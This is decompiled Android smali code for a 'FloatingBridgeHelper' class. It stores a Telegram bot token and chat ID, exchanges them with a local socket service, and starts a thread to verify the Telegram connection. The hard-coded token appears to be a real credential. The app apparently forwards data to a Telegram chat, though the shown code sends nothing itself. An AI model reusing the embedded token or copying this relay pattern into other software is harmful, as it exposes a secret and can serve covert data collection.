.class public Lcom/floatingmenu/FloatingBridgeHelper;
.super Ljava/lang/Object;
.source "FloatingBridgeHelper.java"


# static fields
.field public static final DEFAULT_CHAT_ID:Ljava/lang/String; = "-1003449298803"

.field public static final DEFAULT_TOKEN:Ljava/lang/String; = "9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY"


# direct methods
.method public constructor <init>()V
    .registers 1

    .line 13
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method

.method public static connectAndVerify(Landroid/app/Activity;Ljava/lang/String;Ljava/lang/String;)V
    .registers 6

    .line 73
    const/4 v0, 0x0

    if-eqz p1, :cond_48

    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v1

    if-nez v1, :cond_48

    if-eqz p2, :cond_48

    invoke-virtual {p2}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_1a

    goto :goto_48

    .line 78
    :cond_1a
    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p1

    .line 79
    const-string v1, "8Zaiuwp_kcY"

    invoke-virtual {p1, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v2

    if-eqz v2, :cond_2c

    .line 80
    const-string v2, "8Z-aiuwp_kcY"

    invoke-virtual {p1, v1, v2}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object p1

    .line 82
    :cond_2c
    nop

    .line 83
    invoke-virtual {p2}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p2

    .line 85
    const-string v1, "Verifying Telegram connection..."

    invoke-static {p0, v1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    .line 87
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/floatingmenu/FloatingBridgeHelper$1;

    invoke-direct {v1, p1, p2, p0}, Lcom/floatingmenu/FloatingBridgeHelper$1;-><init>(Ljava/lang/String;Ljava/lang/String;Landroid/app/Activity;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 154
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 155
    return-void

    .line 74
    :cond_48
    :goto_48
    const-string p1, "Please enter both Bot Access Key and Destination ID."

    invoke-static {p0, p1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p0

    invoke-virtual {p0}, Landroid/widget/Toast;->show()V

    .line 75
    return-void
.end method

.method public static loadConfig()[Ljava/lang/String;
    .registers 11

    .line 18
    const-string v0, "8Zaiuwp_kcY"

    const-string v1, "UTF-8"

    const-string v2, "9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY"

    .line 19
    const-string v3, "-1003449298803"

    .line 20
    nop

    .line 22
    const/4 v4, 0x2

    const/4 v5, 0x1

    const/4 v6, 0x0

    const/4 v7, 0x0

    :try_start_d
    new-instance v8, Ljava/net/Socket;

    const-string v9, "127.0.0.1"

    const v10, 0xbca2

    invoke-direct {v8, v9, v10}, Ljava/net/Socket;-><init>(Ljava/lang/String;I)V
    :try_end_17
    .catchall {:try_start_d .. :try_end_17} :catchall_90

    .line 23
    :try_start_17
    invoke-virtual {v8}, Ljava/net/Socket;->getOutputStream()Ljava/io/OutputStream;

    move-result-object v7

    .line 24
    const-string v9, "GET_CONFIG\n"

    invoke-virtual {v9, v1}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v9

    invoke-virtual {v7, v9}, Ljava/io/OutputStream;->write([B)V

    .line 25
    invoke-virtual {v7}, Ljava/io/OutputStream;->flush()V

    .line 26
    new-instance v7, Ljava/io/BufferedReader;

    new-instance v9, Ljava/io/InputStreamReader;

    invoke-virtual {v8}, Ljava/net/Socket;->getInputStream()Ljava/io/InputStream;

    move-result-object v10

    invoke-direct {v9, v10, v1}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;Ljava/lang/String;)V

    invoke-direct {v7, v9}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 27
    invoke-virtual {v7}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v1

    .line 28
    if-eqz v1, :cond_86

    const-string v7, "|"

    invoke-virtual {v1, v7}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v7

    if-eqz v7, :cond_86

    .line 29
    const-string v7, "\\|"

    const/4 v9, -0x1

    invoke-virtual {v1, v7, v9}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object v1

    .line 30
    array-length v7, v1

    if-lt v7, v4, :cond_86

    .line 31
    aget-object v7, v1, v6

    if-eqz v7, :cond_70

    aget-object v7, v1, v6

    invoke-virtual {v7}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v7

    invoke-virtual {v7}, Ljava/lang/String;->isEmpty()Z

    move-result v7

    if-nez v7, :cond_70

    .line 32
    aget-object v7, v1, v6

    invoke-virtual {v7}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v2

    .line 33
    invoke-virtual {v2, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v7

    if-eqz v7, :cond_70

    .line 34
    const-string v7, "8Z-aiuwp_kcY"

    invoke-virtual {v2, v0, v7}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v0

    move-object v2, v0

    .line 37
    :cond_70
    aget-object v0, v1, v5

    if-eqz v0, :cond_86

    aget-object v0, v1, v5

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_86

    .line 38
    aget-object v0, v1, v5

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v3
    :try_end_86
    .catchall {:try_start_17 .. :try_end_86} :catchall_8d

    .line 45
    :cond_86
    nop

    .line 46
    :try_start_87
    invoke-virtual {v8}, Ljava/net/Socket;->close()V

    goto :goto_96

    :catchall_8b
    move-exception v0

    goto :goto_96

    .line 42
    :catchall_8d
    move-exception v0

    move-object v7, v8

    goto :goto_91

    :catchall_90
    move-exception v0

    .line 45
    :goto_91
    if-eqz v7, :cond_96

    .line 46
    invoke-virtual {v7}, Ljava/net/Socket;->close()V
    :try_end_96
    .catchall {:try_start_87 .. :try_end_96} :catchall_8b

    .line 49
    :cond_96
    :goto_96
    new-array v0, v4, [Ljava/lang/String;

    aput-object v2, v0, v6

    aput-object v3, v0, v5

    return-object v0
.end method

.method public static saveConfig(Ljava/lang/String;Ljava/lang/String;)Z
    .registers 7

    .line 53
    const-string v0, "UTF-8"

    .line 55
    const/4 v1, 0x0

    :try_start_3
    new-instance v2, Ljava/net/Socket;

    const-string v3, "127.0.0.1"

    const v4, 0xbca2

    invoke-direct {v2, v3, v4}, Ljava/net/Socket;-><init>(Ljava/lang/String;I)V
    :try_end_d
    .catchall {:try_start_3 .. :try_end_d} :catchall_60

    .line 56
    :try_start_d
    invoke-virtual {v2}, Ljava/net/Socket;->getOutputStream()Ljava/io/OutputStream;

    move-result-object v1

    .line 57
    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    const-string v4, "SET_CONFIG|"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    const-string v3, "|"

    invoke-virtual {p0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    const-string p1, "\n"

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 58
    invoke-virtual {p0, v0}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object p0

    invoke-virtual {v1, p0}, Ljava/io/OutputStream;->write([B)V

    .line 59
    invoke-virtual {v1}, Ljava/io/OutputStream;->flush()V

    .line 60
    new-instance p0, Ljava/io/BufferedReader;

    new-instance p1, Ljava/io/InputStreamReader;

    invoke-virtual {v2}, Ljava/net/Socket;->getInputStream()Ljava/io/InputStream;

    move-result-object v1

    invoke-direct {p1, v1, v0}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;Ljava/lang/String;)V

    invoke-direct {p0, p1}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 61
    invoke-virtual {p0}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object p0

    .line 62
    const-string p1, "OK"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0
    :try_end_56
    .catchall {:try_start_d .. :try_end_56} :catchall_5d

    .line 66
    nop

    .line 67
    :try_start_57
    invoke-virtual {v2}, Ljava/net/Socket;->close()V
    :try_end_5a
    .catchall {:try_start_57 .. :try_end_5a} :catchall_5b

    goto :goto_5c

    :catchall_5b
    move-exception p1

    .line 62
    :goto_5c
    return p0

    .line 63
    :catchall_5d
    move-exception p0

    move-object v1, v2

    goto :goto_61

    :catchall_60
    move-exception p0

    .line 64
    :goto_61
    nop

    .line 66
    if-eqz v1, :cond_69

    .line 67
    :try_start_64
    invoke-virtual {v1}, Ljava/net/Socket;->close()V
    :try_end_67
    .catchall {:try_start_64 .. :try_end_67} :catchall_68

    goto :goto_69

    :catchall_68
    move-exception p0

    .line 64
    :cond_69
    :goto_69
    const/4 p0, 0x0

    return p0
.end method
